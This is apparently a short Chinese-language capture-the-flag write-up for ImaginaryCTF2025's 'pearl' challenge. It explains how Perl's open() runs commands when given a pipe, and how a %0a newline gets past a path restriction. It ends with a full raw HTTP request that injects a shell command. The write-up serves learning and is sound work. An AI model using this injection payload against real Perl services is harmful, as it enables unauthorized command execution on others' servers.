# ImaginaryCTF2025

## pearl

perl语言写的网站 看源码禁的字符就知道是和目录穿越有关 但是他是禁止出现`..`的 搜索发现 perl open函数带上|可以执行命令

具体原理文章 https://www.cnblogs.com/AikN/p/15953194.html

```perl
open(my $fh, $fullpath) or do {
$c->send_error(RC_INTERNAL_SERVER_ERROR, "Could not open file.");
next;
```

但是这里都加上了files路由 没办法路径穿越 我们该怎么绕过呢 我是看wp才知道使用%0a绕过files的限制

所以最终发包情况

```
GET /%0Als%20/%7C HTTP/1.1
Host: challenge.imxbt.cn:30322
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9,zh-HK;q=0.8,zh-TW;q=0.7
Cookie: session=eyJpc19ib3QiOmZhbHNlLCJ1c2VybmFtZSI6ImFkbWluIn0.aRSGKA.3Rkxg5KnEcmq5uTReYToTHW_H0o
Connection: keep-alive
```

这样就可以完美执行命令啦